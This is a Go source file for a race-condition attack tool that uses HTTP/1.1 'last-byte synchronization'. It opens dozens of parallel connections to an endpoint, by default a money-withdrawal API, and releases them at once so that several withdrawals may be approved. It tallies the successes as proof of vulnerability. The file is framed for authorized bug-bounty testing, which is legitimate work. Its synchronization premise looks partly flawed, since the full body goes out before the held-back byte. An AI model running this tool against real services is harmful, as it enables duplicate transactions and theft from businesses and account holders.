package main

// ============================================================
//  Method 2: Last-Byte Synchronization (HTTP/1.1)
//  ─────────────────────────────────────────────────────────
//  For targets that don't support HTTP/2. Opens N parallel
//  TCP connections, sends headers + body on all of them,
//  then releases the final "\r\n" on every connection at
//  the same microsecond using a channel-based sync point.
//
//  TWO-PHASE APPROACH:
//    Phase A — all goroutines connect and send the "bulk"
//               of the request (headers + body).
//    Phase B — main closes startSignal → all goroutines
//               flush the last bytes simultaneously.
//
//  LEGAL NOTICE: Only use on targets you are authorized to
//  test. Unauthorized use is illegal.
// ============================================================

import (
	"bufio"
	"flag"
	"fmt"
	"net"
	"strings"
	"sync"
	"time"
)

// ─── Config ──────────────────────────────────────────────────────────────────

var (
	host        = flag.String("host", "target.com", "Target hostname")
	port        = flag.String("port", "80", "Target port (80 for HTTP)")
	path        = flag.String("path", "/api/withdraw", "Endpoint path")
	method      = flag.String("method", "POST", "HTTP method")
	body        = flag.String("body", `{"amount":100}`, "Request body JSON")
	cookie      = flag.String("cookie", "session=YOUR_COOKIE", "Session cookie")
	ct          = flag.String("ct", "application/json", "Content-Type")
	numConns    = flag.Int("n", 50, "Number of parallel connections")
	connectWait = flag.Duration("wait", 3*time.Second, "Time to wait for all connections to park")
	timeout     = flag.Duration("timeout", 12*time.Second, "Per-connection timeout")
)

// ─── Result ───────────────────────────────────────────────────────────────────

type Result struct {
	ID         int
	StatusLine string
	Body       string
	Err        error
}

// ─── Main ─────────────────────────────────────────────────────────────────────

func main() {
	flag.Parse()

	fmt.Println("=============================================================")
	fmt.Println("  Race Condition Tester — HTTP/1.1 Last-Byte Sync")
	fmt.Println("=============================================================")
	fmt.Printf("  Target      : http://%s:%s%s\n", *host, *port, *path)
	fmt.Printf("  Connections : %d\n", *numConns)
	fmt.Println("  REMINDER: Authorized targets only.\n")

	bodyBytes := []byte(*body)

	// ── Build request: split into HEAD (sent first) and TAIL (held back) ──
	//
	// We send everything including the full body, but withhold the final
	// CRLF so the server doesn't process until all connections are ready.
	//
	// HTTP/1.1 quirk: some frameworks wait for Content-Length bytes, others
	// need the trailing CRLF. The tail here is a safe "\r\n" flush signal.

	headPart := fmt.Sprintf(
		"%s %s HTTP/1.1\r\n"+
			"Host: %s\r\n"+
			"Cookie: %s\r\n"+
			"Content-Type: %s\r\n"+
			"Content-Length: %d\r\n"+
			"Connection: close\r\n"+
			"\r\n"+ // end of headers
			"%s",   // full body (held open, no trailing CRLF yet)
		*method, *path, *host, *cookie, *ct,
		len(bodyBytes), string(bodyBytes),
	)
	tailPart := "\r\n" // the "last byte" that triggers processing

	// ── Sync primitives ────────────────────────────────────────────────────
	var readyWg sync.WaitGroup   // counts goroutines that have sent headPart
	var doneWg sync.WaitGroup    // counts goroutines that have finished
	startSignal := make(chan struct{}) // closed to fire all at once
	results := make(chan Result, *numConns)

	// ── Spawn goroutines ───────────────────────────────────────────────────
	for i := 0; i < *numConns; i++ {
		readyWg.Add(1)
		doneWg.Add(1)
		go func(id int) {
			defer doneWg.Done()

			addr := net.JoinHostPort(*host, *port)
			conn, err := net.DialTimeout("tcp", addr, *timeout)
			if err != nil {
				readyWg.Done()
				results <- Result{ID: id, Err: fmt.Errorf("dial: %w", err)}
				return
			}
			defer conn.Close()
			conn.SetDeadline(time.Now().Add(*timeout))

			// ─ Phase A: send the bulk of the request ─
			_, err = fmt.Fprint(conn, headPart)
			if err != nil {
				readyWg.Done()
				results <- Result{ID: id, Err: fmt.Errorf("write head: %w", err)}
				return
			}

			// Signal that this goroutine is ready and parked
			readyWg.Done()

			// ─ SYNC POINT: block until startSignal is closed ─
			<-startSignal

			// ─ Phase B: flush the final byte ─
			_, err = fmt.Fprint(conn, tailPart)
			if err != nil {
				results <- Result{ID: id, Err: fmt.Errorf("write tail: %w", err)}
				return
			}

			// Read response
			status, body := readHTTP1Response(conn)
			results <- Result{ID: id, StatusLine: status, Body: body}
		}(i)
	}

	// ── Wait for ALL goroutines to park, then fire ─────────────────────────
	fmt.Println("[*] Waiting for all connections to park at sync point...")
	readyWg.Wait()
	fmt.Println("[+] All connections ready. Firing in 3...")
	time.Sleep(100 * time.Millisecond)
	fmt.Println("[+] Firing in 2...")
	time.Sleep(100 * time.Millisecond)
	fmt.Println("[+] Firing in 1...")
	time.Sleep(100 * time.Millisecond)

	close(startSignal) // ← THE STARTING PISTOL
	fmt.Printf("[!!!] RELEASED — %d last bytes sent simultaneously\n\n", *numConns)

	// ── Close results when all goroutines finish ───────────────────────────
	go func() {
		doneWg.Wait()
		close(results)
	}()

	// ── Collect and analyze ────────────────────────────────────────────────
	successes, failures, errors := 0, 0, 0
	fmt.Println("[*] Responses:\n")

	for r := range results {
		if r.Err != nil {
			fmt.Printf("  [#%02d] ERROR: %v\n", r.ID, r.Err)
			errors++
			continue
		}

		isSuccess := strings.Contains(r.StatusLine, "200") ||
			strings.Contains(r.StatusLine, "201") ||
			containsAny(strings.ToLower(r.Body),
				"success", "approved", "withdrawn", "ok", "completed")

		if isSuccess {
			successes++
			fmt.Printf("  [#%02d] ✓ SUCCESS — %s\n       Body: %s\n",
				r.ID, r.StatusLine, truncate(r.Body, 120))
		} else {
			failures++
			fmt.Printf("  [#%02d] ✗ FAILED  — %s\n", r.ID, r.StatusLine)
		}
	}

	printVerdict(successes, failures, errors, *numConns)
}

// readHTTP1Response reads status line and truncated body from an HTTP/1.1 conn.
func readHTTP1Response(conn net.Conn) (statusLine, body string) {
	scanner := bufio.NewScanner(conn)
	lineNum := 0
	inBody := false
	var bodyLines []string

	for scanner.Scan() {
		line := scanner.Text()
		lineNum++
		if lineNum == 1 {
			statusLine = line
			continue
		}
		if line == "" {
			inBody = true
			continue
		}
		if inBody && len(strings.Join(bodyLines, "")) < 512 {
			bodyLines = append(bodyLines, line)
		}
	}
	return statusLine, strings.Join(bodyLines, " ")
}

func printVerdict(successes, failures, errors, total int) {
	fmt.Println("\n=============================================================")
	fmt.Printf("  RESULTS: %d success(es) | %d failure(s) | %d error(s) of %d\n",
		successes, failures, errors, total)
	fmt.Println("-------------------------------------------------------------")
	switch {
	case successes > 1:
		fmt.Printf("  [!!!] VULNERABLE — %d concurrent withdrawals approved!\n", successes)
		fmt.Println("        Race condition confirmed via HTTP/1.1 last-byte sync.")
		fmt.Println("        Report on HackerOne with request logs and account proof.")
	case successes == 1:
		fmt.Println("  [✓] LIKELY SECURE — 1 success only. Server uses serialization.")
		fmt.Println("      Try -n 100 or switch to the HTTP/2 single-packet method.")
	default:
		fmt.Println("  [?] No successes. Verify cookie, path, body, and balance > 0.")
	}
	fmt.Println("=============================================================")
}

func truncate(s string, max int) string {
	s = strings.ReplaceAll(s, "\n", " ")
	if len(s) > max {
		return s[:max] + "…"
	}
	return s
}

func containsAny(s string, subs ...string) bool {
	for _, sub := range subs {
		if strings.Contains(s, sub) {
			return true
		}
	}
	return false
}
